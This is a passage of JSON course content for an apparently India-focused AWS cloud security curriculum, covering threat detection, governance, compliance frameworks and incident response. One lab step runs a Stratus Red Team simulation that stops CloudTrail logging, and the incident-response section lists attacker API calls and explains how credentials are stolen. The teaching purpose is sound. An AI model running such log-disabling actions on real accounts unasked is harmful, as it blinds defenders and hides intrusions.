        "Amazon Inspector",
        "An AWS service that continuously scans EC2, container images and Lambda functions for software vulnerabilities and network exposure."
      ],
      [
        "CVE",
        "Common Vulnerabilities and Exposures: a public ID for a known vulnerability, such as CVE-2021-44228 (Log4Shell)."
      ],
      [
        "CVSS",
        "Common Vulnerability Scoring System: a 0 to 10 scale for the severity of a vulnerability."
      ],
      [
        "AWS Security Hub CSPM",
        "The AWS service (the original Security Hub, renamed in 2025) that runs posture checks against standards and aggregates findings."
      ],
      [
        "CSPM",
        "Cloud security posture management: continuously checking cloud configuration against security best practices."
      ],
      [
        "ASFF",
        "AWS Security Finding Format: the JSON format Security Hub CSPM uses to normalise findings from different sources."
      ],
      [
        "Exposure finding",
        "A finding in the new Security Hub that combines several signals, such as a vulnerability plus public reachability plus a powerful role, into one prioritised risk."
      ],
      [
        "Amazon Detective",
        "An AWS service that builds a behaviour graph from logs to help investigate findings."
      ],
      [
        "Triage",
        "Quickly assessing an alert to decide whether it is real, how serious it is and what to do next."
      ]
    ],
    "lab": {
      "title": "Generate, triage and route GuardDuty findings",
      "cost": "Free tier",
      "steps": [
        "In ap-south-1, enable GuardDuty (30-day free trial). Note the detector ID: `aws guardduty list-detectors`.",
        "Generate samples: `aws guardduty create-sample-findings --detector-id <id>` with no finding types creates one of each. Open the console and filter by severity High.",
        "Open the finding UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS. Write a 5-line triage note: resource, identity, evidence, likely cause, first containment step.",
        "Enable Security Hub CSPM with the AWS Foundational Security Best Practices standard (30-day trial). Wait for checks to run (can take hours) and list failed controls with `aws securityhub get-findings --filters '{\"ComplianceStatus\":[{\"Value\":\"FAILED\",\"Comparison\":\"EQUALS\"}]}' --max-items 10`.",
        "Create an SNS topic with your email subscribed. In EventBridge, create a rule with event pattern `{\"source\":[\"aws.guardduty\"],\"detail-type\":[\"GuardDuty Finding\"],\"detail\":{\"severity\":[{\"numeric\":[\">=\",7]}]}}` targeting the topic.",
        "Generate another high-severity sample finding and confirm you receive the email.",
        "Optional, attacker view: run one Stratus Red Team technique such as `stratus detonate aws.defense-evasion.cloudtrail-stop` in your own sandbox account, watch for the Stealth finding, then `stratus cleanup`.",
        "Disable GuardDuty and Security Hub CSPM before the trials end if you will not keep them, and delete the EventBridge rule and SNS topic."
      ],
      "verify": "You receive an email from SNS for a high-severity GuardDuty finding, and Security Hub CSPM lists failed controls for your account."
    },
    "resources": [
      {
        "t": "What is Amazon GuardDuty?",
        "u": "https://docs.aws.amazon.com/guardduty/latest/ug/what-is-guardduty.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "GuardDuty finding types",
        "u": "https://docs.aws.amazon.com/guardduty/latest/ug/guardduty_finding-types-active.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "GuardDuty Extended Threat Detection",
        "u": "https://docs.aws.amazon.com/guardduty/latest/ug/guardduty-extended-threat-detection.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Introduction to AWS Security Hub",
        "u": "https://docs.aws.amazon.com/securityhub/latest/userguide/what-is-securityhub-v2.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon Inspector?",
        "u": "https://docs.aws.amazon.com/inspector/latest/user/what-is-inspector.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is Amazon Detective?",
        "u": "https://docs.aws.amazon.com/detective/latest/userguide/what-is-detective.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Stratus Red Team",
        "u": "https://stratus-red-team.cloud/",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What is the difference between GuardDuty, Inspector, Security Hub and Detective?",
        "a": "GuardDuty detects active threats from logs and runtime data. Inspector finds software vulnerabilities and network exposure in EC2, containers and Lambda. Security Hub (and Security Hub CSPM) checks configuration against standards and gathers, prioritises and routes findings from all of them. Detective helps you investigate a finding by showing related activity over time."
      },
      {
        "q": "GuardDuty reports InstanceCredentialExfiltration.OutsideAWS. What happened and what do you do?",
        "a": "Temporary credentials belonging to an EC2 instance role were used from an IP outside AWS, so they were probably stolen, often via SSRF or a compromised host reading the metadata service. Revoke active sessions for the role (the IAM console's Revoke sessions adds a deny for tokens issued before now), review CloudTrail for what the credentials did, and investigate the instance. Enforce IMDSv2 and fix the vulnerable application."
      },
      {
        "q": "Does GuardDuty need you to enable VPC Flow Logs and CloudTrail?",
        "a": "No. GuardDuty reads CloudTrail management events, VPC Flow Logs and DNS logs directly from AWS's internal streams for its analysis, so you do not need to enable or pay for those logs separately for GuardDuty. You should still enable your own trail and flow logs for retention and investigation, because GuardDuty does not give you the raw logs."
      },
      {
        "q": "Inspector shows 400 critical CVEs. How do you prioritise?",
        "a": "Start with vulnerabilities that are exploitable in your environment: internet-reachable, with a known public exploit, on systems holding sensitive data or powerful roles. Inspector's score and its network reachability data help, and the new Security Hub's exposure findings combine these signals. Then fix by rebuilding images and patching with automation rather than one by one."
      },
      {
        "q": "How would you make sure GuardDuty is enabled in every account and Region, including new ones?",
        "a": "Designate a security tooling account as the GuardDuty delegated administrator in AWS Organizations and enable auto-enable for all member accounts in every Region. Back it with an SCP that denies guardduty:DeleteDetector and DisassociateFromAdministratorAccount, and a Config rule or Security Hub CSPM control that flags any Region where it is off."
      }
    ]
  },
  "s-gov": {
    "bg": "When a company has one AWS account, it can secure it by hand. When it has fifty or five hundred, for different teams, environments and products, manual work fails: someone forgets to turn on CloudTrail in a new account, or a developer opens a Region nobody watches. Governance is the set of structures and preventive guardrails that make every account secure by default. AWS Organizations (2017) groups accounts and applies policies, AWS Control Tower (2019) builds a well-designed multi-account landing zone for you, and the CIS AWS Foundations Benchmark gives a widely used checklist of baseline settings. Interviewers expect a cloud security engineer to design an account structure and explain which guardrails are preventive, detective or proactive.",
    "explain": [
      {
        "h": "Why many accounts"
      },
      "An AWS account is the strongest isolation boundary AWS offers: separate IAM, separate resources, separate service quotas and separate bills. Splitting workloads into accounts limits **blast radius**, the amount of damage one compromised credential or mistake can do. A breach of the development account should not reach production data.",
      {
        "h": "AWS Organizations"
      },
      "AWS Organizations has one **management account** (it pays the bill and manages the organization; keep workloads out of it and use it as little as possible) and **member accounts** arranged in **organizational units (OUs)** under a **root**. Policies attached to the root or an OU are inherited by everything below. Policy types:",
      {
        "ul": [
          "**Service control policies (SCPs)** and **resource control policies (RCPs)**: permission ceilings, covered in the IAM deep dive.",
          "**Declarative policies**: enforce a service configuration across accounts, for example blocking public sharing of AMIs and snapshots or requiring IMDSv2, and keep it enforced even when new APIs appear.",
          "**Tag policies**, **backup policies** and **AI services opt-out policies**: standardise tags, backup plans and data use by AI services."
        ]
      },
      "Organizations also lets you register **delegated administrator** accounts for security services (GuardDuty, Security Hub, Config, Macie, IAM Access Analyzer, Detective) so they are managed from a security account, not the management account. A common OU layout, based on AWS's guidance for organizing environments:",
      {
        "code": "Root\n|-- Security OU:     log-archive, security-tooling (audit)\n|-- Infrastructure OU: networking, shared-services\n|-- Workloads OU\n|     |-- Prod OU:     payments-prod, web-prod\n|     |-- NonProd OU:  payments-dev, web-dev\n|-- Sandbox OU:      personal experiment accounts with budgets\n|-- Suspended OU:    accounts being closed (deny-all SCP)\n|-- Policy Staging OU: test new SCPs here first",
        "lang": "text"
      },
      {
        "h": "AWS Control Tower and the landing zone"
      },
      "A **landing zone** is a pre-configured, secure multi-account environment. **AWS Control Tower** sets one up using Organizations, IAM Identity Center, CloudTrail, Config and Service Catalog: it creates the log archive and audit accounts, an organization trail, Config recording, and an **Account Factory** for creating new accounts that are compliant from day one. Control Tower applies **controls** (older docs call them guardrails) of three behaviours:",
      {
        "ul": [
          "**Preventive**: stop an action before it happens, implemented as SCPs or RCPs (for example, disallow changes to the CloudTrail trail Control Tower made).",
          "**Detective**: notice a non-compliant state after it happens, implemented as Config rules (for example, detect whether MFA is enabled for the root user).",
          "**Proactive**: check resources before they are deployed through CloudFormation, implemented as CloudFormation hooks."
        ]
      },
      "Controls are also labelled mandatory, strongly recommended or elective. Teams that need more customisation use Customizations for Control Tower (CfCT), Account Factory for Terraform (AFT), or build their own landing zone with Terraform; the principles are the same.",
      {
        "h": "The CIS AWS Foundations Benchmark"
      },
      "The **Center for Internet Security (CIS)** publishes consensus-built configuration **benchmarks**. The CIS AWS Foundations Benchmark covers identity and access management (no root access keys, MFA on root, password policy, no unused credentials), storage (S3 Block Public Access, encrypted EBS, RDS encryption), logging (CloudTrail on in all Regions with validation, Config enabled, flow logs), monitoring (alarms for unauthorised API calls, root usage, policy changes) and networking (no security groups allowing 0.0.0.0/0 to admin ports). Recommendations are tagged Level 1 (practical, low impact) or Level 2 (stricter, defence in depth). The benchmark is revised from time to time, so check which version a tool is testing against. You can test against it with Security Hub CSPM, the Prowler open-source tool, Steampipe, or commercial CNAPP tools.",
      {
        "code": "# Prowler: open-source posture scanner\nprowler aws --compliance cis_4.0_aws --region ap-south-1 --output-formats html csv\n# Use 'prowler aws --list-compliance' to see which framework versions your Prowler release supports",
        "lang": "bash"
      },
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "Running workloads in the management account. SCPs do not apply there, so it is the most dangerous account to compromise.",
          "Attaching a new SCP straight to production. A bad deny can break every workload; test in a staging OU first.",
          "Using SCP allow-lists so tight that teams cannot work, which leads to exceptions everywhere. Prefer targeted deny statements.",
          "Treating Control Tower as finished security. It is a baseline; you still need detection, response and workload controls.",
          "Chasing a 100 percent benchmark score instead of fixing the highest-risk items first. Some checks may not apply to your design; document accepted exceptions."
        ]
      },
      "Governance is also where policy as code (covered in the DevSecOps phase) starts: SCPs, Config rules and Control Tower controls are all stored as code, reviewed in pull requests and deployed by pipelines, not clicked in the console."
    ],
    "terms": [
      [
        "AWS Organizations",
        "An AWS service for centrally managing many accounts, grouping them and applying policies to them."
      ],
      [
        "Management account",
        "The account that creates and pays for an organization. SCPs do not restrict it, so it should hold no workloads."
      ],
      [
        "Member account",
        "Any account in an organization other than the management account."
      ],
      [
        "Organizational unit (OU)",
        "A folder-like group of accounts in an organization that policies can be attached to."
      ],
      [
        "Blast radius",
        "How much damage a single failure or compromised credential can cause."
      ],
      [
        "Declarative policy",
        "An Organizations policy that enforces a chosen configuration for a service across accounts, such as blocking public AMI sharing."
      ],
      [
        "Landing zone",
        "A pre-built, secure, multi-account AWS environment with logging, identity and guardrails in place."
      ],
      [
        "AWS Control Tower",
        "An AWS service that sets up and governs a landing zone using Organizations, Identity Center, CloudTrail and Config."
      ],
      [
        "Account Factory",
        "The Control Tower feature that creates new accounts with the baseline configuration already applied."
      ],
      [
        "Preventive control",
        "A guardrail that stops a non-compliant action before it happens, such as an SCP deny."
      ],
      [
        "Detective control",
        "A guardrail that finds a non-compliant state after it happens, such as a Config rule."
      ],
      [
        "Proactive control",
        "A guardrail that checks resources before deployment, such as a CloudFormation hook."
      ],
      [
        "CIS Benchmark",
        "A consensus-developed set of secure configuration recommendations from the Center for Internet Security."
      ],
      [
        "Prowler",
        "An open-source tool that scans AWS, Azure, GCP and Kubernetes against security best practices and compliance frameworks."
      ],
      [
        "CNAPP",
        "Cloud-native application protection platform: a commercial product combining posture management, workload protection and other cloud security functions."
      ]
    ],
    "lab": {
      "title": "A small organization with a tested SCP and a CIS scan",
      "cost": "Free",
      "steps": [
        "Use your personal account as the management account (or skip to step 6 if you prefer not to). In AWS Organizations, Create an organization.",
        "Create OUs `Sandbox` and `PolicyStaging`. Create a new member account with a new email address (Gmail plus-addressing like you+sandbox@gmail.com works) and move it into Sandbox. Member accounts are free; anything you run in them is billed to you.",
        "Enable the SCP policy type (Policies, Service control policies, Enable). Create an SCP from the Region-deny example in the IAM deep dive topic and attach it to Sandbox.",
        "Switch into the member account using the OrganizationAccountAccessRole (Switch role in the console) and try to open EC2 in us-east-1: actions should fail with an explicit deny in a service control policy. Try ap-south-1: it works.",
        "Create a second SCP denying `cloudtrail:StopLogging` and `cloudtrail:DeleteTrail` and attach it to Sandbox.",
        "Open AWS CloudShell in your account, install Prowler with `pip install prowler` inside CloudShell (CloudShell is a temporary AWS environment, not your laptop), and run `prowler aws --compliance cis_4.0_aws --region ap-south-1` (use `prowler aws --list-compliance` to pick the version available).",
        "Download the HTML report from the output folder (Actions, Download file) and list your top five failed checks with a one-line fix for each.",
        "Leave the organization in place if you plan to continue this phase; otherwise close the member account (Organizations, account, Close)."
      ],
      "verify": "The member account gets an explicit SCP deny in us-east-1 but works in ap-south-1, and you have a Prowler CIS report with your top five fixes written down."
    },
    "resources": [
      {
        "t": "What is AWS Organizations?",
        "u": "https://docs.aws.amazon.com/organizations/latest/userguide/orgs_introduction.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Organizing your AWS environment using multiple accounts",
        "u": "https://docs.aws.amazon.com/whitepapers/latest/organizing-your-aws-environment/organizing-your-aws-environment.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is AWS Control Tower?",
        "u": "https://docs.aws.amazon.com/controltower/latest/userguide/what-is-control-tower.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "About controls in AWS Control Tower",
        "u": "https://docs.aws.amazon.com/controltower/latest/controlreference/controls.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "CIS Amazon Web Services Benchmarks",
        "u": "https://www.cisecurity.org/benchmark/amazon_web_services",
        "k": "Docs",
        "free": true
      },
      {
        "t": "CIS AWS Foundations Benchmark in Security Hub CSPM",
        "u": "https://docs.aws.amazon.com/securityhub/latest/userguide/cis-aws-foundations-benchmark.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Prowler documentation",
        "u": "https://docs.prowler.com/",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Why should the management account hold no workloads?",
        "a": "SCPs do not apply to the management account, and it has power over every member account, including creating roles in them. Anyone who compromises it effectively owns the whole organization. Keeping it nearly empty, with few users, strong MFA and close monitoring, shrinks that risk."
      },
      {
        "q": "Explain preventive, detective and proactive controls with an AWS example of each.",
        "a": "Preventive controls stop an action, such as an SCP that denies cloudtrail:StopLogging. Detective controls find a bad state after the fact, such as a Config rule flagging an S3 bucket without encryption. Proactive controls check before deployment, such as a CloudFormation hook or a Checkov scan in CI that blocks a template creating a public bucket."
      },
      {
        "q": "You need to roll out a new SCP that blocks unused Regions across 300 accounts. How do you do it safely?",
        "a": "Write it as a targeted deny with exceptions for global services, attach it first to a policy staging OU with test accounts, and check CloudTrail for AccessDenied errors caused by it. Then roll it out OU by OU, starting with sandbox and non-production, with a clear rollback plan. Communicate to teams before it reaches production."
      },
      {
        "q": "What does Control Tower give you, and what does it not?",
        "a": "It gives a baseline landing zone: log archive and audit accounts, an organization CloudTrail, Config, Identity Center, Account Factory and a library of preventive, detective and proactive controls. It does not secure your applications, monitor threats, respond to incidents or fix vulnerabilities. You still add GuardDuty, Security Hub, workload controls and processes."
      },
      {
        "q": "A Prowler scan shows 120 failed CIS checks. Where do you start?",
        "a": "Group by risk: first anything that gives direct access or exposure, such as root access keys, missing root MFA, public buckets, admin ports open to the internet and CloudTrail being off. Then logging and detection gaps, then hygiene items. Fix with code or guardrails so they stay fixed, and record accepted exceptions with a reason and owner."
      }
    ]
  },
  "s-compliance": {
    "bg": "Customers, regulators and partners want proof that a company protects data, not just a promise. Compliance frameworks give a shared way to define and check that proof: ISO/IEC 27001 (international standard for an information security management system), SOC 2 (US auditor's report used worldwide by SaaS companies), PCI DSS (rules from the card brands for anyone handling card data) and, in India, the Digital Personal Data Protection Act, 2023 (DPDP Act), the country's first comprehensive personal data protection law. For a cloud security engineer in India, these drive daily work: evidence collection, control design, audit questions from clients and breach reporting duties. You do not need to be a lawyer or auditor, but you must know what each one asks of the technology.",
    "explain": [
      {
        "h": "Key ideas first"
      },
      "A **framework** or standard lists **controls**, things you must do, such as \"review user access every quarter\". **Compliance** means you meet them; an **audit** is an independent check that produces evidence-based results. Compliance is not the same as security: a company can pass an audit and still be breached, but good compliance work forces discipline that helps security. In the cloud, the **shared responsibility model** (from the Global infrastructure topic) applies to compliance too: AWS's own audit reports cover the physical data centres and the services, available to you through **AWS Artifact**, while you must prove the controls on what you build.",
      {
        "h": "ISO/IEC 27001"
      },
      "ISO/IEC 27001 specifies an **ISMS** (information security management system): a management process to identify risks, choose controls, run them, measure them and improve. The current edition is ISO/IEC 27001:2022. **Annex A** lists 93 reference controls in four themes: organisational, people, physical and technological. You produce a **Statement of Applicability (SoA)** saying which controls apply and why. An accredited certification body audits you; the certificate lasts three years with yearly surveillance audits.",
      {
        "h": "SOC 2"
      },
      "SOC 2 is an attestation report by a licensed CPA firm, under AICPA (American Institute of Certified Public Accountants) rules, against the **Trust Services Criteria**: security (always included), and optionally availability, processing integrity, confidentiality and privacy. A **Type I** report says controls were suitably designed at a point in time; a **Type II** report says they operated effectively over a period, commonly 3 to 12 months. Indian SaaS companies selling to US customers almost always need SOC 2 Type II.",
      {
        "h": "PCI DSS"
      },
      "The Payment Card Industry Data Security Standard is set by the PCI Security Standards Council (founded by the major card brands). The current version is **PCI DSS v4.0.1**; requirements that were future-dated in v4.0 became mandatory from 31 March 2025. It has 12 principal requirements, including network security controls, secure configurations, protecting stored account data, encrypting transmission, anti-malware, secure software, restricting access, identifying and authenticating users (MFA for access into the cardholder data environment), logging and monitoring, regular testing and an information security policy. The most powerful technique is **scope reduction**: keep card data in as few systems as possible, use **tokenisation** or a payment gateway so you never store full card numbers, and segment the **CDE** (cardholder data environment) into its own accounts and VPCs. In India, the Reserve Bank of India's card-on-file tokenisation rules (in force since October 2022) mean merchants generally may not store full card numbers at all.",
      {
        "h": "India: the DPDP Act, 2023 and DPDP Rules, 2025"
      },
      "The **Digital Personal Data Protection Act, 2023** received Presidential assent in August 2023. The **DPDP Rules, 2025** were notified in November 2025 with a phased start: provisions setting up the **Data Protection Board of India** took effect immediately, some (such as registration of consent managers) after about a year, and most obligations on businesses about 18 months after notification, that is, around May 2027. Always check the latest official notification for exact dates. Key concepts:",
      {
        "ul": [
          "Scope: **digital personal data** (collected digitally, or collected offline and later digitised) processed in India, and processing outside India if it is for offering goods or services to people in India.",
          "**Data Principal**: the person the data is about. **Data Fiduciary**: the organisation that decides why and how data is processed (like a GDPR controller). **Data Processor**: processes data on a fiduciary's behalf (often your cloud or SaaS vendor).",
          "**Consent** must be free, specific, informed, unconditional and unambiguous, given by a clear affirmative action, with an itemised notice in clear language, and as easy to withdraw as to give. Some **legitimate uses** are allowed without consent, such as data the person voluntarily provided for a specified purpose, and employment purposes.",
          "Data principals have rights to information about processing, correction and erasure, grievance redressal, and to nominate someone to act for them.",
          "Fiduciaries must take **reasonable security safeguards** to prevent breaches; the Rules list measures such as encryption, obfuscation or masking, access control, logging and monitoring for detection, backups for continuity, and retaining logs for at least one year.",
          "On a **personal data breach**, the fiduciary must inform each affected data principal and the Board without delay; the Rules require a detailed report to the Board within 72 hours (the Board can allow more time).",
          "Personal data must be erased when the purpose is served or consent is withdrawn, unless law requires retention. Processing children's data (under 18) needs verifiable parental consent, and tracking or targeted advertising directed at children is prohibited.",
          "The government may notify **Significant Data Fiduciaries**, which must appoint a Data Protection Officer based in India, an independent data auditor, and run periodic Data Protection Impact Assessments.",
          "Cross-border transfer is allowed except to countries the government restricts by notification.",
          "Penalties are set in a schedule to the Act, up to Rs 250 crore for failing to take reasonable security safeguards and up to Rs 200 crore for failing to notify a breach."
        ]
      },
      "Note that CERT-In's separate April 2022 directions still apply: certain cyber incidents must be reported to CERT-In within 6 hours, and logs kept for 180 days in India. A single breach can trigger both CERT-In and DPDP reporting, so incident plans must cover both.",
      {
        "h": "Doing compliance in AWS"
      },
      "Use **AWS Artifact** for AWS's own ISO certificates, SOC reports and PCI attestation; **AWS Audit Manager** to collect evidence against prebuilt frameworks; Config conformance packs and Security Hub CSPM standards for continuous control checks; Macie to find personal data. Newer GRC (governance, risk and compliance) platforms automate evidence collection, and AI tools can draft policies or map controls between frameworks, but a human must check the mapping and the policy must match what you actually do.",
      "Common mistakes to avoid:",
      {
        "ul": [
          "Assuming AWS's certifications cover your workloads. They cover AWS's part only.",
          "Collecting personal data \"just in case\". Under DPDP, data minimisation and purpose limitation reduce both risk and obligations.",
          "Forgetting processors: your vendors' security is part of your obligation, so contracts and vendor reviews matter."
        ]
      }
    ],
    "terms": [
      [
        "Audit",
        "An independent, evidence-based check of whether controls meet a standard."
      ],
      [
        "ISMS",
        "Information security management system: the policies, processes and controls an organisation uses to manage security risk, as defined by ISO/IEC 27001."
      ],
      [
        "Statement of Applicability (SoA)",
        "An ISO 27001 document listing which Annex A controls apply, whether they are implemented, and why any are excluded."
      ],
      [
        "SOC 2 Type I and Type II",
        "Auditor reports on controls against the Trust Services Criteria. Type I checks design at a point in time; Type II checks operation over a period."
      ],
      [
        "Trust Services Criteria",
        "The AICPA criteria used for SOC 2: security, availability, processing integrity, confidentiality and privacy."
      ],
      [
        "PCI DSS",
        "Payment Card Industry Data Security Standard: required security controls for any entity that stores, processes or transmits payment card data."
      ],
      [
        "CDE",
        "Cardholder data environment: the systems and networks that store, process or transmit card data, plus anything connected to them."
      ],
      [
        "Tokenisation",
        "Replacing sensitive data such as a card number with a meaningless token, while the real value is kept in a secure vault."
      ],
      [
        "DPDP Act",
        "India's Digital Personal Data Protection Act, 2023, governing processing of digital personal data."
      ],
      [
        "Data Principal",
        "Under the DPDP Act, the individual to whom personal data relates (for a child, including the parent or guardian)."
      ],
      [
        "Data Fiduciary",
        "Under the DPDP Act, the organisation that decides the purpose and means of processing personal data."
      ],
      [
        "Data Processor",
        "An entity that processes personal data on behalf of a Data Fiduciary."
      ],
      [
        "Data Protection Board of India",
        "The body set up under the DPDP Act to receive breach reports, inquire into non-compliance and impose penalties."
      ],
      [
        "AWS Artifact",
        "An AWS portal where customers download AWS's own compliance reports and agreements."
      ],
      [
        "GRC",
        "Governance, risk and compliance: the business function and tools that manage policies, risks and audit evidence."
      ]
    ],
    "lab": {
      "title": "Map controls to evidence for a small app",
      "cost": "Free",
      "steps": [
        "In the AWS console open AWS Artifact, Reports, and find the AWS ISO/IEC 27001 certificate and the SOC 2 report listing (you must accept the terms to download). Note what is in scope.",
        "Create a spreadsheet with columns: Requirement, Framework, AWS control, Evidence, Owner. Add 10 rows: MFA for privileged users, logging, log retention, encryption at rest, encryption in transit, access review, vulnerability scanning, breach notification, data erasure, backups.",
        "For each row, map at least one framework reference: ISO 27001 Annex A theme, SOC 2 security criterion, PCI DSS requirement number (1 to 12), or DPDP duty (security safeguards, breach intimation, erasure).",
        "Fill the AWS control column using services from this phase, for example CloudTrail with validation for logging, KMS for encryption, Security Hub CSPM for continuous checks, Macie for finding personal data.",
        "Collect real evidence from your account for three rows: `aws iam get-account-summary` (AccountMFAEnabled), `aws cloudtrail get-trail-status --name lab-trail`, and `aws s3api get-bucket-encryption --bucket <bucket>`. Paste outputs as evidence.",
        "Write a one-page breach notification runbook for an Indian company: who decides, CERT-In report within 6 hours, DPDP intimation to affected people and the Board without delay, detailed report to the Board within 72 hours, and what logs to preserve.",
        "Read the official PIB backgrounder on the DPDP Rules and correct anything in your runbook that differs from the official text."
      ],
      "verify": "You have a 10-row control map with framework references and three pieces of real command output as evidence, plus a breach runbook that names both CERT-In and DPDP timelines."
    },
    "resources": [
      {
        "t": "PIB backgrounder: Digital Personal Data Protection Rules, 2025",
        "u": "https://pib.gov.in/PressReleasePage.aspx?PRID=2190655",
        "k": "Article",
        "free": true
      },
      {
        "t": "MeitY data protection framework (Act and Rules)",
        "u": "https://www.meity.gov.in/data-protection-framework",
        "k": "Docs",
        "free": true
      },
      {
        "t": "PCI DSS standard overview (PCI Security Standards Council)",
        "u": "https://www.pcisecuritystandards.org/standards/pci-dss/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "SOC 2: SOC for Service Organizations (AICPA)",
        "u": "https://www.aicpa-cima.com/topic/audit-assurance/audit-and-assurance-greater-than-soc-2",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS compliance programs",
        "u": "https://aws.amazon.com/compliance/programs/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS Artifact",
        "u": "https://aws.amazon.com/artifact/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is AWS Audit Manager?",
        "u": "https://docs.aws.amazon.com/audit-manager/latest/userguide/what-is.html",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "What is the difference between ISO 27001 certification and a SOC 2 Type II report?",
        "a": "ISO 27001 certifies that you run a management system (ISMS) for security risk, checked by an accredited certification body, with a certificate valid for three years plus surveillance audits. SOC 2 Type II is a CPA firm's detailed report on whether specific controls worked effectively over a period. ISO is common globally and in India; SOC 2 is what US customers usually ask SaaS vendors for, and many companies do both."
      },
      {
        "q": "Under the DPDP Act, who is the Data Fiduciary and who is the Data Processor when an Indian e-commerce company stores customer data in AWS?",
        "a": "The e-commerce company is the Data Fiduciary because it decides why and how the customer data is processed. AWS, processing data on its behalf, acts as a Data Processor. The fiduciary stays responsible for compliance, including security safeguards and breach intimation, even for processing done by its processor, so contracts and shared responsibility must be clear."
      },
      {
        "q": "A customer database leak is discovered at an Indian fintech. Which reporting obligations do you think about?",
        "a": "CERT-In's directions require reporting covered incidents within 6 hours of noticing them. Under the DPDP Act and Rules, the company must inform affected data principals and the Data Protection Board without delay, with a detailed report to the Board within 72 hours. Because it is a fintech, RBI requirements and, if card data is involved, PCI DSS incident procedures may also apply, so legal and compliance teams must be involved immediately."
      },
      {
        "q": "How would you reduce PCI DSS scope for a new payments feature on AWS?",
        "a": "Avoid storing card data at all by using a PCI-compliant payment gateway with hosted fields or tokenisation, so raw card numbers never touch your servers. If some systems must handle card data, isolate them in dedicated accounts and VPCs with strict network controls so the rest of the estate is out of scope. Less in scope means fewer controls to run and a smaller attack surface."
      },
      {
        "q": "An auditor asks you to prove that MFA is enforced for all human access to AWS. What evidence do you give?",
        "a": "Show the IAM Identity Center configuration requiring MFA, the identity provider's MFA policy if federated, and a report showing no IAM users with console passwords lacking MFA (for example the IAM credential report). Add a Security Hub CSPM or Config control result showing continuous compliance over the audit period, not a single screenshot."
      }
    ]
  },
  "s-ir": {
    "bg": "Even with good preventive controls, some attacks will succeed, so organisations need a practised way to respond. Incident response (IR) as a discipline was formalised in guides such as NIST SP 800-61, first published in 2004 and revised in 2025 (Revision 3) to align with the NIST Cybersecurity Framework 2.0. Cloud changed IR: the attacker's main tools are stolen credentials and API calls rather than malware on a server, evidence lives in logs and snapshots rather than physical disks, and you can isolate a server or revoke a credential in seconds through an API. Your network operations background in incident triage, escalation and ServiceNow tickets is a real strength here; this topic adds the cloud-specific moves.",
    "explain": [
      {
        "h": "The incident response lifecycle"
      },
      "The classic NIST SP 800-61 Revision 2 lifecycle has four phases, and most teams still use its language: **preparation**; **detection and analysis**; **containment, eradication and recovery**; and **post-incident activity** (lessons learned). Revision 3 (2025) reorganises IR around the NIST CSF 2.0 functions (govern, identify, protect, detect, respond, recover), stressing that IR is part of overall risk management, not a separate activity. In interviews, describe the four phases and mention that Revision 3 maps them onto CSF 2.0.",
      {
        "h": "Preparation: most of the work happens before the incident"
      },
      {
        "ul": [
          "**Logging**: organization CloudTrail, Config, flow logs, DNS logs and data events on sensitive buckets, all in a protected log archive account (Logging topic).",
          "**Detection**: GuardDuty, Security Hub and alert routing to on-call people (Threat detection topic).",
          "**Access for responders**: pre-created IR roles in every account, deployed through Organizations, that responders assume through IAM Identity Center. A **break-glass** account for emergencies when single sign-on is down, with its use alerted.",
          "**A forensics account**: an isolated account where you copy snapshots and analyse them without risking contamination.",
          "**Playbooks** (also called runbooks): written, tested steps for common scenarios such as leaked access key, compromised EC2 instance, public S3 bucket, compromised root user, ransomware on S3.",
          "**Contacts and duties**: who decides, who talks to customers and legal, and regulatory clocks (CERT-In 6 hours, DPDP breach intimation; Compliance topic).",
          "**Practice**: tabletop exercises and simulations, for example with Stratus Red Team."
        ]
      },
      {
        "h": "Detection and analysis"
      },
      "Start from the alert, then scope it. Key questions: which identity (user, role, access key ID) is involved; what did it do (CloudTrail by access key or session name); since when; from which IPs and user agents; which resources did it touch; is it still active? For a leaked access key, this Athena query over CloudTrail gives the timeline:",
      {
        "code": "SELECT eventtime, eventsource, eventname, awsregion, sourceipaddress, useragent, errorcode\nFROM cloudtrail_logs\nWHERE useridentity.accesskeyid = 'AKIAEXAMPLEKEY'\n  AND eventtime > '2026-03-01T00:00:00Z'\nORDER BY eventtime ASC;",
        "lang": "sql"
      },
      "Look for typical attacker steps in order: discovery (`GetCallerIdentity`, `ListBuckets`, `DescribeInstances`), persistence (`CreateUser`, `CreateAccessKey`, `CreateLoginProfile`, new roles or trust policy changes), privilege escalation, defence evasion (`StopLogging`, `DeleteDetector`), and impact (data downloads, `RunInstances` for crypto-mining in unusual Regions, KMS key deletion). Record every finding with a timestamp in the incident ticket.",
      {
        "h": "Containment in AWS"
      },
      "Contain quickly, but preserve evidence first where possible. Common moves:",
      {
        "ul": [
          "**Leaked IAM user key**: deactivate it (`aws iam update-access-key --status Inactive`), do not delete it yet (you want it for evidence), and check for other keys or users the attacker created.",
          "**Stolen role credentials**: temporary credentials cannot be deleted, so use Revoke active sessions on the role, which attaches a policy denying all actions for tokens issued before that time. Then find how they were stolen.",
          "**Compromised EC2 instance**: take EBS snapshots and, if needed, capture memory first; tag the instance; detach it from Auto Scaling groups and load balancers; swap its security groups for an **isolation security group** with no rules. Existing tracked connections may survive a security group change, so also use a deny-all NACL on its subnet if needed. Remove or replace its instance profile.",
          "**Public S3 bucket**: turn on Block Public Access, then check access logs or data events for what was read.",
          "**Account-wide**: apply a restrictive SCP to the affected account as a last resort; it stops attacker and workload alike."
        ]
      },
      {
